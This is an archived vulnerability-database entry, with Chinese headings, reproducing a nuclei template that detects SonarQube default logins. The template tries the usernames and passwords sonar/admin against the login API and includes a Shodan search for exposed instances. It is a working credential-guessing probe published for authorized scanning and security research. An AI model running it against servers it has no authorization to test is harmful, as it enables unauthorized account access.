---
title: 'sonarqube-default-login: SonarQube Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: sonarsource
product: SonarQube
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sonarqube/sonarqube-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DeoV7ELgRY2cY_wygMih8CT9epUDLi8wnvGODSycgfyviPHT7GNN1BC2vO9jmREBaCB5ZNDsyr9NtVtXZwPrddZgG_u6ew
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/sonarqube_default_login/
- https://www.acunetix.com/vulnerabilities/web/sonarqube-default-credentials/
- https://s4e.io/tools/sonarqube-default-login-scanner
- https://docs.sonarsource.com/sonarqube-server/8.9/instance-administration/security
- https://superuser.com/questions/637392/what-is-the-default-username-and-password-for-sonarqube
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/sonarqube/sonarqube-default-login.yaml
- https://docs.sonarsource.com/sonarqube-server/9.8/instance-administration/security
- https://community.sonarsource.com/t/new-install-of-enterprise-default-admin-login-not-working/51424
---

# sonarqube-default-login: SonarQube Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DeoV7ELgRY2cY_wygMih8CT9epUDLi8wnvGODSycgfyviPHT7GNN1BC2vO9jmREBaCB5ZNDsyr9NtVtXZwPrddZgG_u6ew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SonarQube
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SonarQube contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: sonarqube-default-login

info:
  name: SonarQube Default Login - Detect
  author: Ep1cSage
  severity: high
  description: |
    SonarQube contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://docs.sonarsource.com/sonarqube/9.6/instance-administration/security/#:~:text=When%20installing%20SonarQube%2C%20a%20default,Password%3A%20admin
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:sonarsource:sonarqube:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    shodan-query: title:"Sonarqube"
    product: sonarqube
    vendor: sonarsource
  tags: default-login,sonarqube,vuln

http:
  - raw:
      - |
        POST /api/authentication/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login={{username}}&password={{password}}

    attack: clusterbomb
    payloads:
      username:
        - sonar
        - admin
      password:
        - sonar
        - admin
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'len(body) == 0'
          - 'contains(set_cookie, "JWT-SESSION=")'
        condition: and
# digest: 4a0a0047304502200a65810e89e9508525b1ba6671ae821ba5e054d96d4c04f552c6bbaf5b73e8b4022100a1fa806e1cd64d43e0c384f6f5cd0de6c0fb765fab50b4f55d4b1733450f8185:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sonarqube-default-login-sonarqube-default-login-detect.yaml`](../../pocs/2025/2025_sonarqube-default-login-sonarqube-default-login-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sonarqube/sonarqube-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/sonarqube_default_login/
- https://www.acunetix.com/vulnerabilities/web/sonarqube-default-credentials/
- https://s4e.io/tools/sonarqube-default-login-scanner
- https://docs.sonarsource.com/sonarqube-server/8.9/instance-administration/security
- https://superuser.com/questions/637392/what-is-the-default-username-and-password-for-sonarqube
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/sonarqube/sonarqube-default-login.yaml
- https://docs.sonarsource.com/sonarqube-server/9.8/instance-administration/security
- https://community.sonarsource.com/t/new-install-of-enterprise-default-admin-login-not-working/51424
